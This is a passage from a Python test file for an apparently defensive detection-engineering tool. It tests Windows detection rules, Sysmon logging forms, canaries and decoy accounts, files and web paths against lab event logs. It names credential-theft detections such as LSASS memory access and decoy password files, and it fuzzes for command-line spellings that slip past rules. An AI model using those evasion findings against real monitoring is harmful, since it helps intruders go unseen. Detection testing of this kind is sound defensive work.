    def test_a_rule_that_misses_the_sensor_s_form_is_a_bypass_and_no_shadow_answers_for_it(self):
        import fuzz
        import sensor
        import yaml
        from unittest import mock

        class Strict:
            id = "strict"
            rule = MappingProxyType(yaml.safe_load(STRICT))

            def tests(self, _kind):
                return [{"Image": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": WhatASensorWrites.TYPED}]

        with mock.patch.object(fuzz, "load_detections", lambda _f=None: [Strict()]), \
                mock.patch.object(fuzz, "shadow_that_fires", lambda _d, _e: "a_shadow_that_reads_everything"):
            report = fuzz.fuzz()["strict"]
        missed = {b["id"].split(":", 1)[1]: b["category"] for b in report["bypasses"]}
        self.assertEqual(missed.get(sensor.FORM), "sensor")
        self.assertNotIn(sensor.FORM, {row["id"].split(":", 1)[1] for row in report["shadowed"]})

    def test_a_rule_from_outside_is_told_what_sysmon_writes_and_its_verdict_is_left_as_it_is(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "rule.yml"
            path.write_text(STRICT, encoding="utf-8")
            told = certify.outside(str(path))
            out = tool("certify", "rule.yml", cwd=Path(tmp))
        self.assertEqual([e["variant"] for e in told["sensor"]], ["sensor_percent_doubled"])
        self.assertIn("%%temp%%", told["sensor"][0]["changed"]["CommandLine"].lower())
        self.assertNotIn("sensor_percent_doubled", {e["variant"] for e in [*told["evasions"], *told["plausible"]]})
        self.assertIn("missed as Sysmon writes it", out.stdout)
        self.assertIn("on Sysmon  the record holds each percent sign of the command line twice", out.stdout)
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "rule.yml"
            path.write_text(PLAIN, encoding="utf-8")
            self.assertEqual(certify.outside(str(path))["sensor"], [])
        self.assertIn("on Sysmon the rule misses", techniques.after("certify", {"state": "held", "sensor": told["sensor"]}))

    def test_the_record_says_what_each_sensor_of_the_lab_host_wrote(self):
        import fuzz
        import sensor
        import yaml
        doc = yaml.safe_load(fuzz.PROGRAMS.read_text(encoding="utf-8"))
        self.assertIn(sensor.FORM, doc["forms"])
        rows = {name: forms[sensor.FORM] for name, forms in doc["sensors"].items()}
        self.assertEqual({name: row["state"] for name, row in rows.items()},
                         {"Sysmon event 1, CommandLine": "written", "Sysmon event 1, ParentCommandLine": "not written",
                          "Security event 4688, CommandLine": "not written"})
        for name, row in rows.items():
            self.assertIn(row["run"], doc["runs"], name)
            self.assertIn("50%done", row["command"], name)
        written = rows["Sysmon event 1, CommandLine"]
        as_run = {"Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": written["command"]}
        self.assertEqual(written["saw"], sensor.written(as_run)["CommandLine"], "what the host's Sysmon wrote is what the gate writes")
        self.assertEqual(sensor.received({**self.SYSMON, "CommandLine": written["saw"]}), written["command"])
        script = (ROOT / "red" / "lab" / "Test-RasdSensorPercent.ps1").read_text(encoding="utf-8")
        self.assertIn("50%done", script)
        self.assertIn("RASD_LAB_HOST", script)


class TheScan(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.report, cls.data = Path(cls.tmp.name) / "scan.md", Path(cls.tmp.name) / "scan.json"
        cls.out = tool("scan", "--sample", "--only", "evidence,silence", "--quiet", "--out", str(cls.report), "--json", str(cls.data))
        cls.doc = json.loads(cls.data.read_text(encoding="utf-8")) if cls.data.is_file() else {}

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def scanned(self, *argv):
        with tempfile.TemporaryDirectory() as tmp:
            data = Path(tmp) / "scan.json"
            out = tool("scan", *argv, "--quiet", "--json", str(data))
            return out, json.loads(data.read_text(encoding="utf-8")) if data.is_file() else {}

    def test_it_runs_the_techniques_chosen_and_each_carries_its_result_and_its_step(self):
        self.assertEqual(self.out.returncode, 0, self.out.stderr + self.out.stdout)
        self.assertEqual([t["technique"] for t in self.doc["techniques"]], ["evidence", "silence"])
        self.assertEqual(self.doc["chosen"], ["evidence", "silence"])
        for one in self.doc["techniques"]:
            self.assertNotIn("failed", one)
            self.assertTrue(one["headline"])
            self.assertTrue(one["next"].startswith("next: "), one["technique"])

    def test_a_canary_s_proof_is_read_by_silence_as_it_is_by_evidence(self):
        """An hour with no registry record: a canary that wrote one on the host lifts prove first in both techniques."""
        from datetime import datetime, timedelta, timezone
        run_key = "T1547.001_registry_run_key_persistence"
        t0 = datetime(2026, 12, 9, 14, 0)
        rows = [{"TimeCreated": (t0 + timedelta(seconds=20 * i)).strftime("%Y-%m-%dT%H:%M:%S.000Z"), "EventID": 1, "EventRecordID": 5000 + i,
                 "Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "FS01.lab.local", "User": "NT AUTHORITY\\SYSTEM",
                 "Image": "C:\\Windows\\System32\\svchost.exe", "CommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p",
                 "ParentImage": "C:\\Windows\\System32\\services.exe", "OriginalFileName": "svchost.exe"} for i in range(120)]
        canary = {"host": "lab-fs01", "seen_host": "FS01", "source": "registry", "state": "alive",
                  "event_time": (t0 - timedelta(days=1)).replace(tzinfo=timezone.utc).timestamp(), "proves": {"logsource": "registry_set", "event_id": None}}
        with tempfile.TemporaryDirectory() as tmp:
            export, proof = Path(tmp) / "hour.jsonl", Path(tmp) / "canary.json"
            export.write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
            proof.write_text(json.dumps({"run": "p2", "generated_utc": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
                                         "canaries": [canary]}), encoding="utf-8")
            _out, bare = self.scanned(str(export), "--only", "evidence,silence")
            _out, shown = self.scanned(str(export), "--only", "evidence,silence", "--proved", str(proof))

        def row(doc):
            return next(r for r in doc["decisions"] if r["detection"] == run_key)
        self.assertEqual(row(bare)["decision"], "prove first")
        self.assertEqual((row(shown)["decision"], row(shown)["decided_by"]), ("deploy", "evidence"), row(shown))
        self.assertIn("quiet attested on 1 of 1 host", row(shown)["says"]["silence"])

    def test_what_infer_is_handed_agrees_in_number_and_counts_a_canary_s_records_apart(self):
        """The lab pilot's third day: "1 are on hosts nothing watches", and three shadow hits that were a board's own."""
        from types import SimpleNamespace
        counts = {"with_break": 0, "with_way": 1, "unwatched": 1, "shadow_hits": 1, "shadow_canary_hits": 3}
        run = SimpleNamespace(found={"infer": {"counts": counts}, "silence": {}, "blindpath": {}, "shadow": {}})
        self.assertEqual(scan.took("infer", run), [
            "silence: 0 of the silent steps fall in a break of the record",
            "blindpath: 1 has a proven way past the rules or a dark sensor; 1 is on a host nothing watches",
            "shadow: 1 shadow hit beside those steps · 3 more on a canary's own records, left out"])
        counts.update(with_way=3, unwatched=2, shadow_hits=0, shadow_canary_hits=0)
        self.assertEqual(scan.took("infer", run)[1:], [
            "blindpath: 3 have a proven way past the rules or a dark sensor; 2 are on hosts nothing watches",
            "shadow: 0 shadow hits beside those steps"])

    def test_a_shadow_s_hit_on_a_record_with_no_command_line_says_what_it_read(self):
        """The lab pilot's first day, 2026-12-08: Sysmon was installed again on the file server, the shadow for a service
        program directly in the Windows folder read the installation, and the scan showed the hit as "7045"."""
        service = {"TimeCreated": "2026-12-08T04:37:43.000Z", "EventID": 7045, "EventRecordID": 2196, "Channel": "System",
                   "Provider_Name": "Service Control Manager", "Computer": "FS01.lab.local", "ServiceName": "Sysmon64",
                   "ImagePath": "C:\\Windows\\Sysmon64.exe", "ServiceType": "user mode service", "StartType": "auto start",
                   "AccountName": "LocalSystem"}
        with tempfile.TemporaryDirectory() as tmp:
            export = Path(tmp) / "day.jsonl"
            export.write_text(json.dumps(service) + "\n", encoding="utf-8")
            _out, doc = self.scanned(str(export), "--only", "shadow")
        shadows = next(t for t in doc["techniques"] if t["technique"] == "shadow")
        hit = [x for x in shadows["result"]["shadows"] if x["hits"]]
        self.assertEqual([x["shadow"] for x in hit], ["T1569.002_suspicious_service_installation.program_in_the_windows_folder"])
        self.assertEqual(hit[0]["samples"], [{"host": "FS01.lab.local", "record": "ImagePath C:\\Windows\\Sysmon64.exe · ServiceName Sysmon64"}])
        self.assertEqual(shadows["headline"], "30 shadow rules replayed on 1 record · 1 hit")
        self.assertEqual(shadows["findings"], ["T1569.002_suspicious_service_installation.program_in_the_windows_folder fired 1 time, "
                                               "the first on FS01.lab.local: ImagePath C:\\Windows\\Sysmon64.exe · ServiceName Sysmon64"])

    def test_a_hit_shows_the_command_line_where_there_is_one_and_the_fields_read_where_there_is_none(self):
        from replay import hit_text
        rule = {"detection": {"selection": {"EventID": 7045, "Provider_Name": "Service Control Manager", "ImagePath|endswith": ".exe"},
                              "named": {"ServiceName|startswith": "PSEXESVC"}, "condition": "selection and not named"}}
        self.assertEqual(hit_text(rule, {"EventID": 1, "CommandLine": "whoami /all", "Image": "C:\\Windows\\System32\\whoami.exe"}), "whoami /all")
        self.assertEqual(hit_text(rule, {"EventID": 7045, "ImagePath": "C:\\Windows\\a.exe", "ServiceName": "a", "AccountName": "LocalSystem"}),
                         "ImagePath C:\\Windows\\a.exe · ServiceName a")
        self.assertEqual(hit_text(rule, {"EventID": 7045, "ImagePath": "C:\\Windows\\" + "a" * 400 + ".exe"}, 40), ("ImagePath C:\\Windows\\" + "a" * 400)[:40])
        self.assertEqual(hit_text(rule, {"EventID": 7045}), "7045", "a record that carries none of them is still shown by its number")
        self.assertEqual(hit_text({}, {"EventID": 11, "Image": "C:\\x.exe"}), "C:\\x.exe")

    def test_a_touch_is_given_to_the_decoy_the_record_names(self):
        """One rule reads every honey account and the crackable account, another every honey file. The scan gave each
        decoy of a rule all of that rule's alerts, so one touch read as a touch of each of them."""
        dc, fs = "LAB-DC01.lab.local", "LAB-FS01.lab.local"

        def logon(minute, account, **more):
            return {"TimeCreated": f"2026-12-10T09:{minute:02d}:00.000Z", "EventID": 4625, "Channel": "Security", "Computer": dc,
                    "TargetUserName": account, "TargetDomainName": "LAB", "Status": "0xc000006d", "SubStatus": "0xc000006a",
                    "LogonType": "3", "AuthenticationPackageName": "NTLM", "WorkstationName": "LAB-WS01", "IpAddress": "10.0.0.7", **more}

        records = [
            logon(1, "svc_backup_adm"), logon(4, "svc_backup_adm"),
            logon(6, "svc_intranet_app"),                                     # read by the honey-account rule alone
            {"TimeCreated": "2026-12-10T09:07:00.000Z", "EventID": 4776, "Channel": "Security", "Computer": dc, "Workstation": "LAB-WS01",
             "PackageName": "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0", "TargetUserName": "svc_intranet_app", "Status": "0xc000006f"},
            {"TimeCreated": "2026-12-10T09:09:00.000Z", "EventID": 4663, "Channel": "Security", "Computer": fs, "SubjectUserName": "lab.user04",
             "ObjectServer": "Security", "ObjectType": "File", "ObjectName": "D:\\Shares\\IT\\Tools\\credentials_backup.kdbx",
             "AccessList": "%%4416", "AccessMask": "0x1", "ProcessName": "System"},
            {"dst_host": "10.0.0.40", "dst_port": 21, "utc_time": "2026-12-10 09:15:02.418221", "logtype": 2000, "node_id": "lab-canary-01",
             "logdata": {"USERNAME": "rasd-canary-0123456789ab", "PASSWORD": "x"}, "USERNAME": "rasd-canary-0123456789ab",
             "src_host": "10.0.0.21", "src_port": 51002},
        ]
        with tempfile.TemporaryDirectory() as tmp:
            export = Path(tmp) / "day.jsonl"
            export.write_text("".join(json.dumps(r) + "\n" for r in records), encoding="utf-8")
            _out, doc = self.scanned(str(export), "--only", "deceive")
        part = next(t for t in doc["techniques"] if t["technique"] == "deceive")
        got = {x["decoy"]: x for x in part["result"]["decoys"]}
        self.assertEqual({k: (x["touched"], x["canary_touches"]) for k, x in got.items() if x["touched"] or x["canary_touches"]},
                         {"honey_account_backup_admin": (2, 0), "crackable_account_intranet": (2, 0), "honey_file_keepass": (1, 0),
                          "decoy_service_canary": (0, 1)})
        self.assertEqual((got["honey_account_helpdesk_asrep"]["touched"], got["honey_spn_intranet"]["touched"],
                          got["honey_file_vpn_codes"]["touched"]), (0, 0, 0))
        self.assertEqual((got["honey_account_backup_admin"]["first"], got["honey_account_backup_admin"]["last"]),
                         ("2026-12-10T09:01:00Z", "2026-12-10T09:04:00Z"))
        self.assertTrue(part["headline"].endswith("· 3 touched · 1 seen to fire on a canary's touch"), part["headline"])
        self.assertIn("honey_account_backup_admin was touched 2 times (2026-12-10T09:01:00Z to 2026-12-10T09:04:00Z, by 10.0.0.7 "
                      f"(recorded on {dc})): nothing legitimate touches a decoy", part["findings"])
        self.assertIn(f"honey_file_keepass was touched 1 time (2026-12-10T09:09:00Z, by lab.user04 (recorded on {fs})): "
                      "nothing legitimate touches a decoy", part["findings"])
        self.assertEqual(sum(x["touched"] for x in got.values()), 5, "a record two rules read is one touch")

    def test_the_watch_can_be_stated_when_the_first_record_is_not_where_it_starts(self):
        """The lab pilot's first day, exported by arrival, holds records stamped 31 hours before the collection began:
        every other channel then read as silent for 31 hours at the start of the window."""
        from datetime import datetime, timedelta
        t0 = datetime(2026, 12, 8, 2, 0)

        def process(when, n, host="FS01.lab.local"):
            return {"TimeCreated": when.strftime("%Y-%m-%dT%H:%M:%S.000Z"), "EventID": 1, "EventRecordID": n,
                    "Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": host, "User": "NT AUTHORITY\\SYSTEM",
                    "Image": "C:\\Windows\\System32\\svchost.exe", "CommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p",
                    "ParentImage": "C:\\Windows\\System32\\services.exe", "OriginalFileName": "svchost.exe"}

        early = {"TimeCreated": (t0 - timedelta(hours=31)).strftime("%Y-%m-%dT%H:%M:%S.000Z"), "EventID": 1000, "EventRecordID": 7,
                 "Channel": "Application", "Computer": "FS01.lab.local", "Provider_Name": "Application Error"}
        rows = [early] + [process(t0 + timedelta(seconds=30 * i), 5000 + i) for i in range(240)]
        with tempfile.TemporaryDirectory() as tmp:
            export = Path(tmp) / "day.jsonl"
            export.write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
            _out, bare = self.scanned(str(export), "--only", "silence")
            _out, stated = self.scanned(str(export), "--only", "silence", "--from", "2026-12-08T02:00:00Z")
            refused = tool("scan", str(export), "--only", "silence", "--from", "yesterday", "--quiet")

        def breaks(doc):
            return [b for b in doc["techniques"][0]["result"]["breaks"] if "Sysmon" in "".join(b["channels"])]
        self.assertTrue(breaks(bare), "by the first record, Sysmon is silent for 31 hours")
        self.assertEqual(breaks(stated), [])
        self.assertEqual(stated["techniques"][0]["result"]["window"]["start"], "2026-12-08 02:00:00")
        self.assertNotEqual(refused.returncode, 0)
        self.assertIn("--from yesterday: not a time", refused.stdout + refused.stderr)

    def test_each_technique_says_what_it_says_by_itself(self):
        log = str(SAMPLE / "lab-day.jsonl")
        alone = tool("doctor", log).stdout
        evidence = next(t for t in self.doc["techniques"] if t["technique"] == "evidence")
        self.assertIn(scan.headline("doctor", evidence["result"]["doctor"]), alone)
        with tempfile.TemporaryDirectory() as tmp:
            tool("silence", log, "--assets", str(SAMPLE / "assets.csv"), "--json", str(Path(tmp) / "s.json"))
            by_itself = json.loads((Path(tmp) / "s.json").read_text(encoding="utf-8"))
        here = next(t for t in self.doc["techniques"] if t["technique"] == "silence")["result"]
        self.assertEqual(here["counts"], by_itself["counts"])

    def test_every_detection_leaves_with_one_decision(self):
        seen = [r["detection"] for r in next(t for t in self.doc["techniques"] if t["technique"] == "evidence")["result"]["doctor"]["rows"]]
        decided = [r["detection"] for r in self.doc["decisions"]]
        self.assertEqual(sorted(decided), sorted(seen))
        self.assertEqual(len(decided), len(set(decided)))
        for r in self.doc["decisions"]:
            self.assertIn(r["decision"], scan.ORDER)
            self.assertTrue(r["why"])
            self.assertIn(r["decided_by"], (scan.EXPORT, *self.doc["chosen"]))
        self.assertEqual(sum(self.doc["counts"].values()), len(decided))
        self.assertIn("## Decisions", self.report.read_text(encoding="utf-8"))

    def test_with_evidence_alone_the_decisions_are_those_of_adopt(self):
        out, doc = self.scanned("--sample", "--only", "evidence")
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        with tempfile.TemporaryDirectory() as tmp:
            tool("adopt", "--sample", "--json", str(Path(tmp) / "a.json"))
            adopted = json.loads((Path(tmp) / "a.json").read_text(encoding="utf-8"))
        self.assertEqual({r["detection"]: (r["decision"], r["why"]) for r in doc["decisions"]},
                         {r["detection"]: (r["decision"], r["why"]) for r in adopted["detections"]})

    def test_silence_moves_a_decision_evidence_alone_would_pass(self):
        # the honey account rule: every field is there and it stayed quiet, so adopt deploys it; silence finds
        # nothing that shows its sensor was set to write the record, so that quiet proves nothing yet
        _, alone = self.scanned("--sample", "--only", "evidence")
        name = "T1078.002_honey_account_authentication"
        self.assertEqual(next(r for r in alone["decisions"] if r["detection"] == name)["decision"], "deploy")
        row = next(r for r in self.doc["decisions"] if r["detection"] == name)
        self.assertEqual((row["decision"], row["decided_by"]), ("prove first", "silence"))
        self.assertIn("its quiet is not evidence on its one host", row["why"])
        self.assertIn("silence", row["says"])

    def test_it_says_what_the_decisions_do_not_rest_on(self):
        self.assertTrue(any(line.startswith("health:") for line in self.doc["not_read"]))
        left = next(line for line in self.doc["not_read"] if line.startswith("not chosen:"))
        for name in ("certify", "shadow", "blindpath", "deceive", "infer"):
            self.assertIn(name, left)
        self.assertEqual(self.doc["rests_on"], ["evidence", "silence"])
        self.assertIn("## Not read", self.report.read_text(encoding="utf-8"))

    def test_the_former_part_names_choose_the_technique_they_became(self):
        out, doc = self.scanned("--sample", "--only", "doctor,adopt")
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertEqual(doc["chosen"], ["evidence"])

    def test_health_is_handed_to_evidence_and_a_break_outweighs_a_quiet_export(self):
        health = ROOT / "samples" / "health"
        out, doc = self.scanned(str(health / "today.jsonl"), "--baseline", str(health / "baseline.json"), "--only", "health,evidence")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        self.assertEqual(doc["chosen"], ["health", "evidence"])
        evidence = next(t for t in doc["techniques"] if t["technique"] == "evidence")
        self.assertTrue(evidence["took"][0].startswith("health: Delivered read for 40 detections"))
        self.assertTrue(evidence["result"]["adopt"]["health_read"])
        row = next(r for r in doc["decisions"] if r["detection"] == "T1003.001_lsass_memory_access")
        self.assertEqual(row["decision"], "fix first")
        self.assertIn("health reads it as blind", row["why"])
        self.assertFalse(any(line.startswith("health:") for line in doc["not_read"]))

    def test_health_reads_your_own_rules_too_and_its_verdict_reaches_their_decision(self):
        health = ROOT / "samples" / "health"
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp) / "rules"
            folder.mkdir()
            (folder / "logon.yml").write_text(LOGON, encoding="utf-8")
            (folder / "plain.yml").write_text(PLAIN, encoding="utf-8")
            out, doc = self.scanned(str(health / "today.jsonl"), "--baseline", str(health / "baseline.json"), "--rules", str(folder),
                                    "--only", "health,evidence")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        part = next(t for t in doc["techniques"] if t["technique"] == "health")
        mine = {r["detection"]: r for r in part["result"]["detections"] if r.get("yours")}
        self.assertEqual(sorted(mine), ["logon", "plain"])
        self.assertEqual(len(part["result"]["detections"]), 42, "the library's 40 and the two given")
        yours = {r["detection"]: r for r in doc["decisions"] if r.get("yours")}
        for name, row in yours.items():
            self.assertIn("health", row["says"], name)
        self.assertIn("your own rules: read by health, evidence", doc["not_read"])
        self.assertEqual({name: r["verdict"] for name, r in mine.items()}, {"logon": "degraded", "plain": "degraded"})
        logon, plain = yours["logon"], yours["plain"]
        self.assertEqual((logon["decision"], logon["decided_by"], logon["says"]["health"]), ("fix first", "health", "degraded"))
        self.assertIn("health reads it as degraded: security from dc01: 15% of its events reach the index more than 5 min", logon["why"])
        self.assertIn("the wait of your own search is not read", logon["why"])
        self.assertEqual((plain["decision"], plain["decided_by"], plain["says"]["health"]), ("fix first", "evidence", "degraded"))

    def test_decoys_of_your_own_are_read_by_deceive_and_their_rules_as_rules_of_yours(self):
        out, doc = self.scanned("--sample", "--mine", "account:dana", "spn:svc_legacy_scan", "file:\\Finance\\Budget\\passwords.xlsx",
                                "webpath:/internal/config-export", "--scanner", "10.20.0.9", "--only", "deceive,evidence,silence")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        part = next(t for t in doc["techniques"] if t["technique"] == "deceive")
        yours = {k["kind"]: k for k in part["result"]["yours"]}
        self.assertEqual({k: (v["state"], v["detection"], v["proven"]) for k, v in yours.items()},
                         {"account": ("armed", "decoys.account", True), "spn": ("armed", "decoys.spn", True),
                          "file": ("not shown", "decoys.file", True), "webpath": ("dark", "decoys.webpath", True)})
        dana = yours["account"]["decoys"]["dana"]
        self.assertEqual((dana["touches"], dana["canary"], dana["first"], dana["last"]), (7, 0, "2026-10-05T09:23:25Z", "2026-10-05T10:44:40Z"))
        self.assertEqual(yours["spn"]["decoys"]["svc_legacy_scan"]["touches"], 2)
        self.assertEqual(yours["webpath"]["scanner_excepted"], ["10.20.0.9"])
        self.assertIn("yours: 4 decoys of 4 kinds · 2 armed · 1 not shown · 1 dark · 2 touched", part["headline"])
        self.assertTrue(part["findings"][0].startswith("your account decoy dana was touched 7 times (2026-10-05T09:23:25Z to "))
        self.assertIn("nothing legitimate touches a decoy", part["findings"][0])
        self.assertIn("your webpath decoys (/internal/config-export): dark: no events for log source 'webserver'", " | ".join(part["findings"]))
        self.assertTrue(part["next"].startswith("next: a decoy was touched; rasd infer"))
        rows = {r["detection"]: r for r in doc["decisions"] if r.get("yours")}
        self.assertEqual(sorted(rows), ["decoys.account", "decoys.file", "decoys.spn", "decoys.webpath", "decoys.webpath.shadow"])
        account = rows["decoys.account"]
        self.assertEqual((account["decision"], account["decided_by"]), ("deploy silent", "evidence"))
        self.assertEqual(account["says"]["deceive"], "1 decoy of yours, armed, touched 7 times")
        self.assertIn("fired on 1", account["says"]["silence"])
        self.assertEqual((rows["decoys.file"]["decision"], rows["decoys.webpath"]["decision"]), ("prove first", "hold"))
        self.assertEqual(doc["mine"][:2], ["account:dana", "spn:svc_legacy_scan"])
        self.assertEqual(sorted(doc["yours"]["rules"]), sorted(rows))
        self.assertTrue(any(line.startswith("your own decoys: read by deceive; the rule of each kind is the library's with your "
                                            "identities, read as a rule of yours by evidence, silence") for line in doc["not_read"]))
        self.assertNotIn(scan.DECOYS, json.dumps(doc), "the folder the rules were written to for the run is named nowhere")
        self.assertEqual(len([r for r in doc["decisions"] if not r.get("yours")]), 40)

    def test_a_canary_s_touch_shows_the_rule_of_a_decoy_of_yours_firing(self):
        def web(when: str, path: str, agent: str = "Mozilla/5.0", ip: str = "10.0.0.21", status: int = 200) -> dict:
            return {"TimeCreated": when, "Computer": "web01.corp.lab", "c-ip": ip, "cs-method": "GET", "cs-uri-stem": path,
                    "cs-uri-query": "", "sc-status": status, "sc-bytes": 98, "cs-referer": "-", "cs-user-agent": agent}
        with tempfile.TemporaryDirectory() as tmp:
            export = Path(tmp) / "web.jsonl"
            rows = [web("2026-12-10T10:00:00Z", "/"), web("2026-12-10T10:05:00Z", "/robots.txt", "curl/8.5.0"),
                    web("2026-12-10T10:10:00Z", "/internal/config-export", "rasd-canary-0123456789ab step=decoy.1;", "10.0.0.50", 404)]
            export.write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
            out, doc = self.scanned(str(export), "--mine", "webpath:/internal/config-export", "--only", "deceive,evidence")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        part = next(t for t in doc["techniques"] if t["technique"] == "deceive")
        mine = part["result"]["yours"][0]
        self.assertEqual((mine["state"], mine["decoys"]["/internal/config-export"]["touches"], mine["decoys"]["/internal/config-export"]["canary"]),
                         ("armed", 0, 1), "a canary's touch is no touch to read as an intrusion")
        self.assertIn("yours: 1 decoy of 1 kind · 1 armed · 0 touched · 1 seen to fire on a canary's touch", part["headline"])
        rows = {r["detection"]: r for r in doc["decisions"] if r.get("yours")}
        rule = rows["decoys.webpath"]
        self.assertEqual((rule["decision"], rule["decided_by"]), ("deploy", "evidence"))
        self.assertIn("it was seen to fire on 1 canary record in the export", rule["why"])
        self.assertEqual(rule["says"]["deceive"], "1 decoy of yours, armed, 1 seen to fire on a canary's touch")
        self.assertEqual(rows["decoys.webpath.shadow"]["decision"], "deploy silent", "the shadow was not shown to fire")

    def test_a_decoy_of_yours_stands_on_the_route_where_the_library_s_of_its_kind_does(self):
        out, doc = self.scanned("--sample", "--mine", "account:dana", "file:\\Finance\\Budget\\passwords.xlsx",
                                "--only", "silence,blindpath,deceive")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        part = next(t for t in doc["techniques"] if t["technique"] == "deceive")
        routes = part["result"]["routes"]
        self.assertEqual((routes["unseen"], routes["past_a_decoy_of_yours"]), (36, 36), "the account decoy is armed, at the credentials stage")
        self.assertIn("36 pass one where a decoy of yours does", " | ".join(part["took"]))
        self.assertEqual({k["kind"]: k["state"] for k in part["result"]["yours"]}, {"account": "armed", "file": "not shown"})
        rows = {r["detection"]: r for r in doc["decisions"] if r.get("yours")}
        self.assertEqual(sorted(rows), ["decoys.account", "decoys.file"])
        self.assertTrue(rows["decoys.account"]["says"]["blindpath"].startswith(
            "a tripwire at the credentials stage, as the library's decoy of its kind. It catches: A spray or a guess that includes a decoy account"))
        self.assertTrue(rows["decoys.file"]["says"]["blindpath"].startswith("a tripwire, as the library's decoy of its kind. It catches: Reading"))

    def test_decoys_of_your_own_are_given_to_deceive_and_refused_without_it(self):
        out = tool("scan", "--sample", "--mine", "account:dana", "--only", "silence", "--quiet")
        self.assertEqual(out.returncode, 2)
        self.assertIn("--mine gives decoys of your own to deceive: choose deceive with it", out.stderr)
        out = tool("scan", "--sample", "--scanner", "10.20.0.9", "--only", "deceive", "--quiet")
        self.assertEqual(out.returncode, 2)
        self.assertIn("--scanner belongs to decoys of your own", out.stderr)
        out = tool("scan", "--sample", "--mine", "dana", "--only", "deceive", "--quiet")
        self.assertEqual(out.returncode, 2)
        self.assertIn("give a decoy as KIND:IDENTITY", out.stderr)
        out, doc = self.scanned("--sample", "--only", "deceive")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        self.assertIn("deceive: no decoy of your own was given; --mine KIND:IDENTITY adds them. The library's decoys are read", doc["not_read"])
        self.assertNotIn("yours", next(t for t in doc["techniques"] if t["technique"] == "deceive")["result"])

    def test_a_run_of_your_own_given_to_the_scan_shows_a_rule_of_yours_firing(self):
        own = ROOT / "samples" / "own"
        with tempfile.TemporaryDirectory() as tmp:
            run = Path(tmp) / "run.json"
            made = tool("evidence", "--steps", str(own / "run.yml"), "--logs", str(own / "run-export.jsonl"),
                        "--rules", str(own / "schtasks_cmd.yml"), "--json", str(run))
            self.assertEqual(made.returncode, 0, made.stderr + made.stdout)
            argv = [str(own / "run-export.jsonl"), "--rules", str(own / "schtasks_cmd.yml"), "--only", "evidence"]
            _out, without = self.scanned(*argv)
            out, doc = self.scanned(*argv, "--witnessed", str(run))
            refused = tool("scan", *argv[:3], "--only", "silence", "--witnessed", str(run), "--quiet")
            alone = tool("scan", argv[0], "--only", "evidence", "--witnessed", str(run), "--quiet")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        before = next(r for r in without["decisions"] if r["detection"] == "schtasks_cmd")
        after = next(r for r in doc["decisions"] if r["detection"] == "schtasks_cmd")
        self.assertEqual((before["decision"], before["why"]),
                         ("deploy silent", "1 alert in the export: read each one, it is an intrusion or a tuning case"))
        self.assertEqual((after["decision"], after["decided_by"]), ("deploy", "evidence"))
        self.assertIn("it was seen to fire on the step 'task that starts a shell' of your own run", after["why"])
        self.assertEqual(refused.returncode, 2)
        self.assertIn("--witnessed gives a run of your own to evidence: choose evidence with it", refused.stderr)
        self.assertEqual(alone.returncode, 2)
        self.assertIn("--witnessed is a run of your own, read for rules of your own", alone.stderr)

    def test_health_chosen_with_nothing_to_compare_is_refused(self):
        out = tool("scan", "--sample", "--only", "health", "--quiet")
        self.assertEqual(out.returncode, 2)
        self.assertIn("--baseline", out.stderr)

    def test_your_own_rules_are_read_beside_the_library_s_and_each_leaves_with_a_decision(self):
        with tempfile.TemporaryDirectory() as tmp:
            folder, data = Path(tmp) / "rules" / "windows", Path(tmp) / "scan.json"
            folder.mkdir(parents=True)
            for name, text in (("weak.yml", WEAK), ("plain.yaml", PLAIN), ("logon.yml", LOGON)):
                (folder / name).write_text(text, encoding="utf-8")
            (folder / "notes.yml").write_text("just: notes\n", encoding="utf-8")
            out = tool("scan", "--sample", "--rules", str(Path(tmp) / "rules"), "--only", "certify", "--quiet", "--json", str(data))
            doc = json.loads(data.read_text(encoding="utf-8"))
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        part = doc["techniques"][0]
        self.assertEqual(part["technique"], "certify")
        self.assertEqual(len(part["result"]["rules"]), 3)
        self.assertIn("your own: 3 rules · 1 with a spelling that slips past · 1 with one that may · 0 held · 1 not tried", part["headline"])
        self.assertTrue(any("weak.yml" in line for line in part["findings"]))
        self.assertTrue(any(line.startswith("your own rules: read by certify") for line in doc["not_read"]))
        yours = {r["detection"]: r for r in doc["decisions"] if r.get("yours")}
        self.assertEqual({name: (r["decision"], r["decided_by"]) for name, r in yours.items()},
                         {"weak": ("fix first", "certify"), "plain": ("prove first", "certify"), "logon": ("deploy", "the export")})
        self.assertEqual(yours["weak"]["says"], {"the export": "every field it reads is in the export", "certify": "slips"})
        self.assertEqual(doc["yours"], {"rules": ["logon", "plain", "weak"], "not_read": [],
                                        "counts": {"deploy": 1, "deploy silent": 0, "prove first": 1, "fix first": 1, "hold": 0}})

    def test_the_techniques_that_read_the_export_read_it_through_your_own_rules_too(self):
        with tempfile.TemporaryDirectory() as tmp:
            folder, data = Path(tmp) / "rules", Path(tmp) / "scan.json"
            folder.mkdir()
            (folder / "logon.yml").write_text(LOGON, encoding="utf-8")
